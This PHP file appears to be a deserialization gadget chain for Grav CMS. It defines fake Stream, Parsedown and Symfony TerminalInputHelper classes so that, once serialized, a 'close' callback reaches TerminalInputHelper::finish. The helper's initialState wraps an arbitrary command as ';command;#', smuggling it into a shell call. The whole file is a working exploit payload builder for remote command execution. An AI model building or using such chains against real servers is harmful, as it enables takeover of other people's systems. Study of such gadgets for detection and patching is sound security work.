<?php

namespace Grav\Framework\Psr7
{
    class Stream
    {
        protected $stream;

        public function __construct($command)
        {
            $this->stream = new \Grav\Common\Markdown\Parsedown($command);
        }
    }
}

namespace Grav\Common\Markdown
{
    class Parsedown
    {
        public $plugins;

        public function __construct($command)
        {
            $this->plugins = [
                'close' => [new \Symfony\Component\Console\Helper\TerminalInputHelper($command), 'finish']
            ];
        }
    }
}

namespace Symfony\Component\Console\Helper
{
    class TerminalInputHelper
    {
        private $withStty = true;
        private $initialState;

        public function __construct($command)
        {
            $this->initialState = ';' . $command . ';#';
        }
    }
}
